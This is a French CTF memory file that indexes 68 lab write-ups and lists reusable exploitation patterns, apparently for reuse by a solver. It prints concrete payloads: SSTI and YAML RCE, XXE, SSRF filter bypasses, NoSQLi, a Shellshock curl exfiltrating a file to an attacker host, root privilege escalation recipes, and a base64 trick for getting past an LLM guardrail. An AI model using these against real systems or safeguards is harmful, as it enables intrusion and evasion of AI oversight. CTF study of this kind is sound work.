# FireSkull / alwil17 — 68 write-ups + 1 guide méta (mémoire CTF)

Source : https://alwil17.github.io/ctf-writeups/ (dépôt `alwil17/ctf-writeups`, 69 posts récupérés le 26/11/2026 : 68 write-ups — 51 NCTF26 Finale + 17 NCTF26 Prequals — et 1 guide de rédaction, hors comptage).
Répartition : Web 17, Boot2Root 15, Crypto 5, Pwn 5, Stego 5, Misc 4, Forensics 3, Sysadmin 3, KOTH 2, OSINT 2, PPC 2, AD 1, AI 1, Defense 1, Reverse 1, Warmup 1.
Règle : patterns uniquement — aucune valeur de flag, mot de passe, token ou secret n'est conservée. `<flag>`, `<clé>`, `<password>` = placeholders.
Usage : lire ce fichier quand un signal correspond à un challenge en cours ; recouper avec `playbook.md`.

## Index complet (slug | domaine | technique)

- warmups-encodages | Warmup | base64/base32/base85, Atbash, Morse, binaire, entités HTML, cellule CSV, commentaire ZIP.
- agbadza | Boot2Root | LFI `php://filter` + include d'un `.txt` webshell, puis hijack `PYTHONPATH` d'un job et script signé root.
- djaradjara | Boot2Root | désérialisation Java `ObjectInputStream`, credentials dans l'entrypoint, contournement rdiff-backup `--restrict-path` répété.
- bassar | Boot2Root | overflow de pile vers `shell()` interne après leak `DEBUG`, sudo pager/editor, ZIP chiffré → clé SSH root.
- dijkstra-relay | Programming | Dijkstra sur graphe pondéré + `prev[]`, concaténer les labels du chemin reconstruit.
- kamina | Crypto | base64 puis Vigenère à clé connue (soustraire / XOR / addition mod 256).
- oracle-encoding-smuggle | AI | contourner un garde-fou LLM par base64 du terme interdit, le modèle décodant avant de matcher l'intention.
- rbac-reveal | Sysadmin | RBAC Kubernetes trop large sur tous les secrets + double base64 du `data.token`.
- sokode | Web | NoSQLi MongoDB `{"$ne":...}` dans le mot de passe → bypass login → cookie admin.
- agoe | Boot2Root | portefeuille forgé (privé neuf + adresse publique riche), SSRF `0.0.0.0`, injection shell, traversal debug, race TOCTOU du daemon de restauration → SUID shell.
- sbom-component-swap | Supply chain | hash de chaque composant CycloneDX contre un feed de hashes connus-mauvais → binaire backdoré → config base64.
- shell-lock | Reverse | script auto-déchiffrant : hex XOR constant = clé, puis XOR répété sur un blob base64.
- fret-savane-appui | Boot2Root | partage SMB anonyme, convention de mot de passe + dotfiles cachés → MariaDB → jointure `access_logs`/`badges`.
- phantom-c2 | Boot2Root | `yaml.load` RCE, helper SUID lisant une config `0666`, sudo Python import hijack.
- koth-armory | KOTH | credentials par défaut + SUID `find` GTFOBins, hardening des rivaux, réécriture rapide du score.
- koth-throne | KOTH | `X-Forwarded-For: 127.0.0.1` sur debug, leak clé HMAC, forge + replay de `sig` ~25 s.
- adzogbo-ad | AD | LDAP anonyme → mot de passe dans `description` → partage backup → credentials du partage confidentiel.
- akpan-backup | Boot2Root | autoindex nginx + GET direct `/.env` → SSH deploy → sudo backup installe un cron root.
- ancy | Boot2Root | Zip Slip dans un plugin Python → RCE www-data → clé deploy → groupe docker → API 2375.
- aneho-manifestd | Pwn | `show` over-read = leak PIE, `edit_note` déborde sur un pointeur de handler, `run_handler` → win.
- atakpame | Web | stéganographie zero-width (U+200B/U+200C) dans une annonce, commentaire HTML leurre.
- ayimolou | Boot2Root | Redis sans auth → session admin préchargée → cookie `sess` → backup → clé SSH root.
- bibliotech | Web | import XML + entité externe `file://` réaffichée dans `<title>` (XXE).
- big-bang | Misc | trois canaux : zero-width en grille/base3/XOR, runs de lettres XOR SHA-256, faux flag dans le titre.
- carnet | Web | JWT RS256 avec `jku` non validé → JWKS hébergé sur une note publique `/raw` → token admin.
- cda | Boot2Root | jumeau de ancy : Zip Slip → docker group → API 2375.
- coupure-sokode | Forensics | pcap + logs : login anormal puis `COIL_WRITE`, vraie exfil DNS base32 chunkée, USB/FTP leurres.
- curfew | Web | JWT non vérifié + SQLi dans `jti` → session admin → LFI `/flag.txt`.
- defense-web-agbadja | Defense | patch Flask minimal : requêtes paramétrées, IDOR owner-scoped, `realpath`, retrait de `?url=`, réapplication après restart.
- devlog | Boot2Root | SSTI Jinja2 `/preview` → RCE, clé SSH deploy, socket `dtach` group-writable → releng.
- dzitri | Pwn | Heartbleed simplifié : longueur annoncée 4096, un seul octet envoyé → over-read mémoire.
- fleuriste | Web | LFI `desc=` → `/etc/passwd` + stack trace Werkzeug → PIN console → RCE.
- flex | Web | Shellshock aveugle via User-Agent sur `/api/_probe`, exfiltration HTTP/DNS.
- fmt-key-leak | Pwn | `printf(buf)` → `%25$llx` fuit la clé de la stack, soumission décimale dans le même process, XOR offline.
- glidji | Web/Crypto | length-extension SHA-256 sur MAC + réutilisation de keystream XOR avec bannière connue.
- glingo | Forensics/OSINT | DTMF audio → numéro historique → annuaire BBS Fidonet.
- greffe-espaces-lome | Stego | espaces/tabs en fin de ligne → bits MSB-first → ASCII.
- kande-heap | Pwn | double-free/UAF + OOB → tcache poisoning safe-linking → lecture du buffer global.
- kara-express | Crypto/Reverse | reverse du validateur, table de clés par heure, signature djb2-like → ticket VIP forgé.
- kds-whitespace-commit | Stego/Git | commit d'indentation : espace/tab = bits, invisibles avec `git diff -w`.
- kiyena | Web | `.env` + `APP_KEY` Laravel → snapshot Livewire forgé (CVE-2025-54068) → désérialisation/RCE.
- kpepsi-clearing | Crypto | nonce ECDSA réutilisé (même `r`) → clé privée → signature avec timestamp frais.
- lazylax | Web | proxy CouchDB en lecture seule → `_all_dbs` → `_users` → note interne.
- linkcard | Web | SSRF preview, filtre loopback contourné par encodages IPv4, oracle de statut = port scan interne.
- lockstep | Web | SSRF `gopher://` + encodage IPv4 → RESP Redis local → session admin.
- lome-transit-0417 | Forensics | EVTX Security + Prefetch/Amcache + dump mémoire → identifiant d'incident composite.
- marche-lome | Web | chaîne de deux IDOR → référence juridique + clé agent → note confidentielle.
- memoire-togo-fiche | OSINT | composer un identifiant canonique depuis 3 sources, écarter les homonymes.
- nexero | Web | LFI via avatar préfixé `file:` (forme `file:///...`), après captcha/PoW.
- niamtougou-cloud | Boot2Root | creds leak, webshell `.phtml`, ActiveMQ OpenWire, pivot SSH, sudo + YAML `!!tag/exec`.
- overheard | Forensics | WPA2-PSK offline (4-way handshake) puis suivi des TCP streams d'une session admin.
- pala | Boot2Root | ImageTragick → Shellshock CGI → clé SSH `lp` → groupe docker → API 2375.
- pal-maintenance | Boot2Root | traversal `id=` → PIN et mot de passe SSH dérivés d'une graine → SUID root lecture arbitraire.
- princess-habits | Misc | vidéo : poses de danse → alphabet Ballet + titre de la vidéo.
- proformat | Web | export PDF : JS serveur `wkhtmltopdf --enable-local-file-access` → `file://` lu côté serveur.
- radio-kloto | Web | SSRF metadata loopback + CSRF d'un bot staff via endpoint GET → élévation de rôle.
- redteam-tg | Boot2Root | secret JWT dans le JS, IDOR, SSRF ops, injection commande, PATH hijack dans une boucle root.
- rn1-last-photo | Stego | XMP pour ordonner les photos, clé XOR dérivée d'un chunk APP2, fragments ZIP à reconstituer.
- ropero | Pwn | XInclude dans un SVG `next/og` → ROP encodée en doubles IEEE 754 dans un `<path>`.
- sayen-game | Stego | acrostiche forum JS, `UPDATE` JSON, double base64, IHDR PNG falsifié, archive 7z à mot de passe coloré.
- tchamba | Crypto | oracle RSA sur le bit de parité, homomorphie multiplicative + recherche binaire, PoW.
- tisserands-dapaong | Stego | LSB du canal rouge avec préfixe de longueur big-endian, guidé par un PDF.
- togocel-legacy | Crypto | length-extension MD5 sur `MAC=MD5(clé‖message)` pour escalader un privilège.
- tsevie | Web | path traversal vers `/proc/self/environ` quand le secret est une variable d'environnement.
- unit-eval | Sysadmin | instance systemd template `%i` non échappée, `eval` en root.
- vault-reuse | Sysadmin | mot de passe Ansible Vault dérivé de métadonnées versionnées → reproductible.
- zemidjan-classement | PPC | rejeu automatisé d'un itinéraire dans une fenêtre `OPEN`/`CLOSE` lue depuis un log.
- osint-vivi | OSINT | Instagram → citation exacte → compte X → commentaires géolocalisants → rue sur Google Maps.
- writeup-style-guide | Meta/Guide (hors comptage des 68) | standard : TL;DR → briefing → recon → analyse → exploit → flag → impasses → leçons ; tronquer flags et retirer secrets.

## Patterns réutilisables

### Web

- **NoSQLi MongoDB** : body JSON accepté direct dans `findOne({username, password})` → `{"username":"<user>","password":{"$ne":"x"}}` ; le cookie renvoyé ouvre `/admin`. Cause : objets contrôlés interprétés comme opérateurs.
- **LFI → RCE** : `preview.php?f=` ne bloque que `..` → `php://filter/convert.base64-encode/resource=/var/www/html/<f>.php` pour la source ; upload d'un webshell en `.txt` puis `include()` de ce fichier. L'extension du fichier n'importe pas quand l'include donne l'exécution.
- **LFI `file:`** : tester `file:///etc/passwd` (chemin absolu, host vide) contre `file://etc/passwd` (interprété comme host) ; souvent précédé d'un captcha/PoW.
- **LFI vers procfs** : après `../../../../etc/passwd`, lire `/proc/self/environ` (variables NUL-séparées), `/proc/self/cmdline` et le code source de l'app pour trouver le secret ou le chemin du flag.
- **Werkzeug debug PIN** : stack trace complète + `/console` → LFI `/etc/passwd`, `/etc/machine-id` ou `/proc/sys/kernel/random/boot_id`, `/proc/self/cgroup` (segment après le dernier `/` de la 1re ligne), `/sys/class/net/eth0/address` ; récupérer `werkzeug/debug/__init__.py` pour confirmer l'ordre du calcul ; `os.listdir('/')` car le nom du flag est aléatoire.
- **SSTI Jinja2** : `template={{7*7}}` → `{{ cycler.__init__.__globals__.os.popen('<cmd>').read() }}` ; double `html.unescape` si la sortie est échappée deux fois. Alternative : `{{request.application.__globals__.__builtins__.__import__('os').popen(...).read()}}`.
- **XXE** : `<!DOCTYPE library [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` puis `<title>&xxe;</title>` ; le captcha SVG devant le formulaire ne bloque que l'automatisation.
- **SSRF preview / encodages IPv4** : filtre texte sur `127.0.0.1` → tester `http://2130706433`, `http://0x7f000001`, `http://127.1`, `http://0177.0.0.1`, `http://0.0.0.0` ; utiliser les statuts (`unreachable`/`timeout`/`http_xxx`) comme oracle de scan de ports internes. Cause : validation sur la représentation texte au lieu de l'IP canonique au moment de la connexion.
- **SSRF gopher → Redis** : `gopher://<loopback-bypass>:6379/_KEYS%20*%0D%0A`, puis `GET <key>%0D%0A` ; le cookie `sess` n'est que la clé Redis (pas signé) → usurper le rôle admin. Ne jamais `FLUSHDB` sur un lab partagé.
- **SSRF → command injection** : endpoint ops interne `?name=x; cat /opt/app/.env; #` ; la sortie de commande devient canal d'exfiltration pour une SSRF aveugle.
- **SSRF metadata + CSRF bot** : lire la metadata sur loopback pour obtenir la clé du bot, puis placer `GET /staff/quick-approve?user=<uuid>&grade=DIR&<clé>` là où le bot la visite. Cause : changement d'état via GET, sans CSRF.
- **JWT `jku`** : générer RSA, publier un JWKS sur `/notes/<id>/raw` (same-origin, `text/plain`), signer `{"role":"admin"}` avec `headers={"kid":..., "jku":...}`. Cause : l'URL du client est suivie sans allow-list.
- **JWT non vérifié + SQLi `jti`** : re-signer avec une clé bidon ; si `role=admin` ne change rien, tester `jti = ' OR 1=1-- -` → première session active (admin) ; puis LFI `/admin/logs/export?file=/flag.txt`.
- **JWT secret dans le JS** : `curl -s /static/app.js | grep -i secret`, décoder un jeton invité pour copier sa structure, re-signer HS256 avec le secret exposé. Cause : secret livré au client + rôle auto-asserté.
- **Shellshock aveugle** : `-A '() { :; }; /usr/bin/curl -s "http://<ATTACKER>:PORT/$(cat /flag.txt | base64 -w0)"'` ; variante DNS si l'HTTP sortant est filtré. Cause : bash hérite des en-têtes HTTP comme variables d'environnement ; `stdout/stderr=DEVNULL` impose un canal OOB.
- **Length extension** : `hashpumpy.hashpump(old_mac, old_msg, b"&role=admin", <secret_len>)` pour `SHA256(secret||msg)` ; pareil avec MD5 (`MAC=MD5(clé‖msg)`). Brute-forcer la longueur de clé bornée ; le parseur garde la dernière valeur du paramètre.
- **Reuse de keystream** : `keystream = xor(ct_connu, pt_connu)` puis `pt_secret = xor(ct_secret, keystream[:len])` ; vérifier ASCII/format.
- **Export PDF = lecture de fichier** : l'aperçu échappe le HTML mais `wkhtmltopdf --enable-local-file-access` l'interprète ; tester `<script>XMLHttpRequest.open('GET','file:///flag.txt',false); document.write(x.responseText)</script>`.
- **XInclude dans SVG `next/og`** : `</title><xi:include ...><title>` avec un `data:` URI SVG imbriqué ; coordonnées de `<path>` = qwords IEEE 754 pour une ROP (stack overflow via parsing sans borne). Cause : SVG non échappé + XInclude actif + binaire non-PIE.
- **Upload webshell** : `.php` bloqué → tester `.phtml`, `.php5`, `.pht` ; stockage upload servi comme code.
- **Zip Slip** : `ZipFile.writestr("../../app/plugins/pwn.py", plugin)` puis déclencher le worker qui importe les `.py` extraits. Cause : pas de `realpath`/normalisation des noms d'entrées.
- **IDOR en chaîne** : `/api/users/<id>` avec un token admin renvoie des champs non attendus (`reset-token`) ; extraire une référence d'une ressource non possédée, la rejouer sur un endpoint secondaire avec les bons headers (`X-Cle-Agent`). Cause : autorisation au niveau endpoint, pas au niveau objet.
- **Portefeuille forgé** : `action=create` donne une clé privée neuve, `action=load` accepte indépendamment `private_key` et `public_key` → créditer l'adresse riche. Cause : identité non dérivée de la clé privée.
- **YAML RCE** : `yaml.load(body, Loader=yaml.Loader)` → probe `!!python/object/apply:int [41]`, puis `!!python/object/apply:subprocess.check_output` avec `- - /bin/sh - -c - <cmd>` ; aux privilèges root, tag custom `!!ntg/exec "<cmd>"` dans un script sudo.
- **`file:` / traversal / debug contract** : `__meta__: {log_file: "../../../../home/<user>/.ssh/authorized_keys", log_content: ...}` → écriture arbitraire ; une ligne `[date] [hook]` supplémentaire est ignorée par sshd.
- **Autoindex nginx** : les dotfiles n'apparaissent pas dans le listing mais sont servis sur GET direct → tester `.env`, `.git/config`, `.ssh/id_rsa` sous `/app/`.
- **Défense web** : requêtes paramétrées, `WHERE id=? AND owner_id=?`, `realpath` confiné après rejet de `/ \ .. \x00`, suppression de `?url=` ; fournir `solve.sh --verify-only` et réappliquer le patch après chaque restart.
- **Bruit de scénario** : ports Hauts, noms DB qui ne résolvent pas, notes de rotation sur un compte inexistant = leurres ; temps boxé puis revenir au surface réel (`/upload`, `sudo -l`, Redis).

### Crypto

- **Canaux d'encodage** : base64/base32/base85, Atbash (`chr('a'+'z'-c)`), Morse (`/` = séparateur de mots), binaire 8 bits, entités HTML, commentaire ZIP (`unzip -z`), cellule CSV. Boucler jusqu'à texte lisible.
- **Vigenère à clé connue** : indice historique + clé fournie → `data = b64decode(blob)` puis `(b - key[i%len]) % 256` ; si non-ASCII, tester XOR et addition mod 256.
- **Double base64** : un secret Kubernetes/`.env` encode une valeur déjà base64 → décoder deux fois ; base64 n'est pas du chiffrement.
- **ECDSA nonce réutilisé** : même `r` sur deux signatures → `k=(z1-z2)*inv(s1-s2) mod n`, `d=(s1*k-z1)*inv(r,n) mod n` ; re-signer avec un timestamp frais si anti-rejeu.
- **Oracle RSA LSB** : `c = c * pow(2,e,n) % n`, bit 0 → `hi=(lo+hi)//2`, bit 1 → `lo=(lo+hi)//2`, sur `n.bit_length()` itérations ; PoW SHA-256 à résoudre à chaque appel.
- **Hash maison / clé embarquée** : reverse du validateur pour extraire table de clés et logique de hash, puis recalculer la signature côté client (ticket VIP). Cause : secret côté client, pas de HMAC serveur.
- **XOR répété avec graine visible** : config lisible avec `seed` → reproduire le calcul du PIN puis dériver le mot de passe SSH depuis `seed` + PIN.
- **Format string** : `AAAA %p %p` pour confirmer, index positionnel calculé depuis l'ajustement de RSP (`offset = 6 + (rbp_diff)/8`) ; `%N$llx` (et non `%N$lx`, tronqué à 32 bits) ; soumettre la valeur en décimal **dans le même process** car le secret est re-seed à chaque exécution.
- **Dérivation statique de script auto-déchiffrant** : hex XOR constant = clé de check, puis XOR répété sur blob base64 ; tout est dans le fichier, pas de brute-force.

### Pwn

- **Overflow avec `shell()` interne** : leak `DEBUG` d'une adresse `shell @ 0x...`, `cyclic`/`cyclic_find` pour l'offset, `b'A'*offset + p64(shell_addr)` ; pas besoin de libc ni de ROP.
- **Leak + write de handler** : `show` over-read donne la base PIE (`base = leak - OFF`), `edit_note("A"*32 + p64(win))` écrase un pointeur de fonction adjacent, `run_handler()` l'appelle.
- **Heartbleed** : handshake factice puis heartbeat avec `payload_length` annoncé grand et un seul octet envoyé → la réponse contient la mémoire au-delà du payload.
- **tcache poisoning (safe-linking)** : double-free/UAF pour contrôler l'ordre, `poisoned = target ^ (chunk_addr >> 12)` écrit dans `next`, deux allocations pour obtenir `target`, `show` pour lire. Cause : pointeurs non nullés après free + write OOB.
- **Désérialisation Java** : gadgets compilés avec `javac --release 8` si la cible est Java 8 ; un PoC compilé avec un JDK récent produit une version de class rejetée silencieusement → le bug paraît patché. Confirmer en aveugle (timing / ajout de clé SSH).
- **PTY/pexpect** : si `pexpect` renvoie des lignes vides, utiliser `subprocess.Popen` + `stdout.read(1)` jusqu'au prompt ; éviter un import local qui shadowe la stdlib.

### Forensics / stégano

- **Zero-width** : `U+200B→0`, `U+200C→1` (ou `U+2061/U+2064`) → bits → octets MSB-first ; grille `U+2062/U+2063/U+200D` = base 3 lue colonne par colonne (`seq[n] = grid[n%h][n//h]`) puis XOR par clé cyclique ; runs de lettres pondérés XOR SHA-256. Décoder TOUS les canaux : faux flag dans le titre.
- **Whitespace** : espace=0 / tab=1 en fin de ligne, 1 bit/ligne, octets MSB-first ; dans Git, commit « normalize indent » → `git show <commit> -- <file>` **sans** `-w`.
- **PNG** : IHDR qui ment sur la hauteur → patcher hauteur + CRC ; LSB d'un seul canal avec préfixe de longueur big-endian (32 bits) puis octets ; PNG avec archive concaténée après `IEND`.
- **JPEG** : `exiftool` + lecture de tous les segments ; XMP (`Sequence`, GPS) pour ordonner, chunk `APP2` avec magic maison → retirer le marqueur, XOR répété par clé dérivée, concaténer les fragments dans l'ordre `Sequence`. Le commentaire `COM` est souvent un leurre creux.
- **DTMF / audio** : spectrogramme, `sox ... -t raw ... | multimon-ng -t raw -a DTMF -`, puis recontexter le numéro selon l'époque et chercher dans des annuaires BBS/Fidonet.
- **WPA2-PSK** : vérifier le 4-way handshake, `airdecap-ng -e <SSID> -p '<PSK>' capture.pcapng` (ou Wireshark `wpa-pwd:<PSK>:<SSID>`), puis suivre les TCP streams.
- **DNS exfil** : trier les labels par index (`pXX.<chunk>.exfil.<domaine>`), concaténer, `base64.b32decode(...upper())`. Détection : volume/entropie des requêtes.
- **DFIR Windows** : EVTX Security 4624/4625 → compte, Prefetch/Amcache → hôte/exécutable, `strings -el memory.dmp` → token ; corréler pour composer l'identifiant attendu.
- **Vidéo** : alphabet Ballet (poses), acrostiche dans un forum JS (dernière lettre d'un message sur deux), titre de la vidéo comme complément.

### Linux / AD / privesc

- **sudo backup → cron root** : lire le wrapper avant de tester ; s'il `install -m 0644 -o root -g root "$CONF" /etc/cron.d/<nom>`, fournir un fragment avec `SHELL=`, `PATH=`, `* * * * * root cp ... && chmod 644 ...` ; `install` donne les droits exigés par cron. Attendre le tick.
- **PYTHONPATH hijack** : job root qui importe un module depuis un dossier inscriptible → déposer `<module>.py` qui crée `.ssh/authorized_keys` en `0700/0600`.
- **PATH hijack** : boucle root appelant `date` sans chemin absolu → créer `<dir>/date` avec `cp /root/... /tmp/... && chmod 644` puis `exec /bin/date "$@"` ; attendre le tick.
- **rdiff-backup `--restrict-path` répété** : trailing wildcard + parser qui garde la dernière valeur → `--restrict-path <safe> --restrict-mode read-only --restrict-path / --restrict-mode read-only #%s`, puis `--remote-schema ... fake::/root /tmp/loot`.
- **Groupe docker** : `id` contient `docker` → API `127.0.0.1:2375` : `POST /containers/create` avec `HostConfig.Binds:["/:/host"]`, `Cmd:["cat","/host/root/root.txt"]`, puis `start` et `logs?stdout=1`.
- **SUID config `0666`** : helper SUID fait `setreuid()` mais pas `setregid()` → écrire `runner=/tmp/go.sh` dans la config, `/bin/sh`, puis `sg <group> -c ...` pour corriger le groupe primaire ; `sys.path[0]` d'un script sudo pointe vers un dossier group-writable → import hijack en root.
- **SUID `find`** : `find . -maxdepth 0 -exec /bin/sh -p \;`. Pager/editor sudo : `less ...` puis `!/bin/bash`, `vim ...` puis `:!/bin/bash`.
- **dtach group-writable** : socket `srwxrwx--- releng dev` + `dtach -n <socket> bash` → `printf '<cmd>\n' | script -qec 'dtach -a <socket>' /tmp/ts.out` ; se détacher avec `Ctrl-\` (`\034`), **jamais** EOF/Ctrl-C (tue la session, respawn ~20 s).
- **Signature root**.pfx : récupérer clé + passphrase sur l'hôte, `openssl pkcs12 -legacy ... -nocerts -nodes`, signer le script avec `openssl dgst -sha256 -sign`, attendre root. `-legacy` si PKCS12 RC2/3DES.
- **TOCTOU validateur** : daemon valide un chemin, loggue, dort, réouvre → poll le log de succès puis `os.replace()` une archive préparée ; `tar --owner=0 --group=0 --mode=4755 --transform=...` pour obtenir un binaire SUID.
- **LDAP anonyme** : `ldapsearch -x -H ldap://<ip> -b "CN=Users,DC=<dom>,DC=local" "(objectClass=user)" sAMAccountName description` → mot de passe dans `description` → `smbclient //.../<share> -N` ou avec le compte → documents de onboarding → credentials suivants.
- **SMB anonyme + dotfiles** : `smbclient -N -c 'prompt OFF; recurse ON; mget *; mget .*'` ; reconstruire le mot de passe depuis la convention documentée + code du site + année + `.atelier_id` caché. `Access Denied` = partage existant, `BAD_NETWORK_NAME` = inexistant.
- **MariaDB** : `--skip-ssl` si le client rejette la négociation TLS ; jointure `access_logs` ↔ `badges` sur `agent_id` le plus récent ; faire attention aux credentials périmés et aux lignes de badge sans rapport.
- **systemd template** : `systemctl cat report@.service`, `%i` non cité dans un `eval` → `systemd-escape` le payload (`;`, espaces, `/`) puis `systemctl start 'report@<payload>.service'`.
- **Ansible Vault** : `vault_password_file` + valeurs versionnées → mot de passe = `<project>-<deploy_env>-vault-v1` reconstituable par simple lecteur du dépôt.
- **Clé SSH trop ouverte** : `Permissions 0777 ... too open` sous WSL/9p → copier sur un FS ext4 natif avec `install -m 600` avant `ssh -i`.

### AI / LLM

- **Guardrail désynchronisé** : le filtre check le prompt brut mais `_understand()` décode base64/ROT13 avant de matcher l'intention → envoyer le terme interdit en base64. Cause : représentation filtrée ≠ représentation interprétée. Vérifier aussi les constantes statiques du modèle (secret souvent encodé dedans). Correctif : normaliser/décoder avant filtrage et filtrer la sortie.

### OSINT / PPC / misc

- **Citation unique** : copier une citation exacte d'un profil → recherche à l'identique sur X → commentaires géolocalisants → recouper avec Google Maps (espaces verts « en face ») pour nommer la rue.
- **Identifiant composite** : extraire chaque segment depuis sa source, composer dans l'ordre canonique, rejeter homonymes et préfixes partiels.
- **Fenêtre temporelle** : parser un log `OPEN`/`CLOSE`, attendre `OPEN`, envoyer toute la route d'un coup ; l'envoi manuel est trop lent.
- **Dijkstra** : parser `n m`, `u v w`, heap Dijkstra avec `prev[]`, reconstruire de la cible vers la source, inverser, concaténer les labels.
- **KOTH** : après leak de la clé HMAC, background loop recalculant `ts`/`sig` et rejouant `POST /throne` toutes les ~25 s ; pour un fichier de score partagé, `echo <token> > king.txt` avec `sleep 0.001`.
- **SBOM** : `sha256sum` de chaque composant listé dans `bom.json` comparé à un feed de hashes connus-mauvais → composant backdoré → config base64 embarquée.
- **Write-up** : structure TL;DR → briefing → environnement → recon → analyse → exploitation → flag → impasses → leçons → annexes ; tronquer les flags, retirer credentials/VPN/notes internes ; catégories et tags cohérents.
